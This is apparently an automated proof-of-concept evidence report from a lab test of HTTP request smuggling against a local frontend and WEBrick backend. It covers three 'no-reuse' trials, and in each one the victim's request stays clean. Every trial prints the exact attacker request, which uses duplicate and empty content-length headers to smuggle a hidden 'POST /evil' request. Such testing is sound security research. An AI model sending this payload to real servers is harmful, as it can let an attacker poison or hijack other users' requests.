# PoC evidence: no-reuse

- Generated: `2026-12-14T20:32:09.299634+00:00`
- Target: `127.0.0.1:18227`
- Mode: `no-reuse`
- Trials: `3`
- Trials meeting expectation: `3`
- Cross-user effect observed: `0`
- Delay between attacker and victim: `20.0 ms`

## Baseline clean GET

- Status: `200`
- OK: `True`
- Request len/sha256: `56` / `0c5b8811011751ece71021192c0dec8611c564c310c6fd9206bf428aa311eb32`
- Response len/sha256: `287` / `0ff5d7d9474f760f4db565cacc67a8f11859056935055666584892ffcf9ecb8d`

```text
"R0VUIC9iYXNlbGluZSBIVFRQLzEuMQ0KaG9zdDogbGFiDQpjb25uZWN0aW9uOiBjbG9zZQ0KDQo="
```

## Trials

### `t0`

- Frontend client ports: attacker `37630`, victim `37646`
- Attacker response status: `200`
- Victim response status: `200`
- Checks: `{"attacker_outer_ok": true, "backend_peer_port_same": false, "cross_user_effect": false, "separate_frontend_connections": true, "victim_clean": true, "victim_poisoned": false}`
- Expectation met: `True`

Attacker request (exact bytes in JSON as base64):

```text
"GET /outer-t0 HTTP/1.1\r\nhost: lab\r\ncontent-length: \r\ncontent-length: 57\r\n\r\nPOST /evil-t0 HTTP/1.1\r\nhost: lab\r\ncontent-length: 38\r\n\r\n"
```

Victim request (exact bytes in JSON as base64):

```text
"GET /victim-t0 HTTP/1.1\r\nhost: lab\r\nconnection: close\r\n\r\n"
```

Victim response summary:

```json
{
  "body_text": "{\"headers\":[[\"aG9zdA==\",\"bGFi\"]],\"method\":\"R0VU\",\"version\":\"MS4x\",\"uri\":\"L3ZpY3RpbS10MA==\",\"body\":\"\",\"peer_addr\":\"192.168.128.4\",\"peer_port\":50004}",
  "echo": {
    "body": "",
    "headers": [
      [
        "host",
        "lab"
      ]
    ],
    "method": "GET",
    "peer_addr": "192.168.128.4",
    "peer_port": 50004,
    "uri": "/victim-t0",
    "version": "1.1"
  },
  "headers": {
    "connection": [
      "close"
    ],
    "content-length": [
      "147"
    ],
    "date": [
      "Mon, 14 Dec 2026 20:32:09 GMT"
    ],
    "server": [
      "WEBrick/1.8.1 (Ruby/3.3.14/2026-11-19)"
    ]
  },
  "status": 200,
  "status_line": "HTTP/1.1 200 OK"
}
```

### `t1`

- Frontend client ports: attacker `37660`, victim `37674`
- Attacker response status: `200`
- Victim response status: `200`
- Checks: `{"attacker_outer_ok": true, "backend_peer_port_same": false, "cross_user_effect": false, "separate_frontend_connections": true, "victim_clean": true, "victim_poisoned": false}`
- Expectation met: `True`

Attacker request (exact bytes in JSON as base64):

```text
"GET /outer-t1 HTTP/1.1\r\nhost: lab\r\ncontent-length: \r\ncontent-length: 57\r\n\r\nPOST /evil-t1 HTTP/1.1\r\nhost: lab\r\ncontent-length: 38\r\n\r\n"
```

Victim request (exact bytes in JSON as base64):

```text
"GET /victim-t1 HTTP/1.1\r\nhost: lab\r\nconnection: close\r\n\r\n"
```

Victim response summary:

```json
{
  "body_text": "{\"headers\":[[\"aG9zdA==\",\"bGFi\"]],\"method\":\"R0VU\",\"version\":\"MS4x\",\"uri\":\"L3ZpY3RpbS10MQ==\",\"body\":\"\",\"peer_addr\":\"192.168.128.4\",\"peer_port\":50022}",
  "echo": {
    "body": "",
    "headers": [
      [
        "host",
        "lab"
      ]
    ],
    "method": "GET",
    "peer_addr": "192.168.128.4",
    "peer_port": 50022,
    "uri": "/victim-t1",
    "version": "1.1"
  },
  "headers": {
    "connection": [
      "close"
    ],
    "content-length": [
      "147"
    ],
    "date": [
      "Mon, 14 Dec 2026 20:32:09 GMT"
    ],
    "server": [
      "WEBrick/1.8.1 (Ruby/3.3.14/2026-11-19)"
    ]
  },
  "status": 200,
  "status_line": "HTTP/1.1 200 OK"
}
```

### `t2`

- Frontend client ports: attacker `37676`, victim `37682`
- Attacker response status: `200`
- Victim response status: `200`
- Checks: `{"attacker_outer_ok": true, "backend_peer_port_same": false, "cross_user_effect": false, "separate_frontend_connections": true, "victim_clean": true, "victim_poisoned": false}`
- Expectation met: `True`

Attacker request (exact bytes in JSON as base64):

```text
"GET /outer-t2 HTTP/1.1\r\nhost: lab\r\ncontent-length: \r\ncontent-length: 57\r\n\r\nPOST /evil-t2 HTTP/1.1\r\nhost: lab\r\ncontent-length: 38\r\n\r\n"
```

Victim request (exact bytes in JSON as base64):

```text
"GET /victim-t2 HTTP/1.1\r\nhost: lab\r\nconnection: close\r\n\r\n"
```

Victim response summary:

```json
{
  "body_text": "{\"headers\":[[\"aG9zdA==\",\"bGFi\"]],\"method\":\"R0VU\",\"version\":\"MS4x\",\"uri\":\"L3ZpY3RpbS10Mg==\",\"body\":\"\",\"peer_addr\":\"192.168.128.4\",\"peer_port\":50038}",
  "echo": {
    "body": "",
    "headers": [
      [
        "host",
        "lab"
      ]
    ],
    "method": "GET",
    "peer_addr": "192.168.128.4",
    "peer_port": 50038,
    "uri": "/victim-t2",
    "version": "1.1"
  },
  "headers": {
    "connection": [
      "close"
    ],
    "content-length": [
      "147"
    ],
    "date": [
      "Mon, 14 Dec 2026 20:32:09 GMT"
    ],
    "server": [
      "WEBrick/1.8.1 (Ruby/3.3.14/2026-11-19)"
    ]
  },
  "status": 200,
  "status_line": "HTTP/1.1 200 OK"
}
```
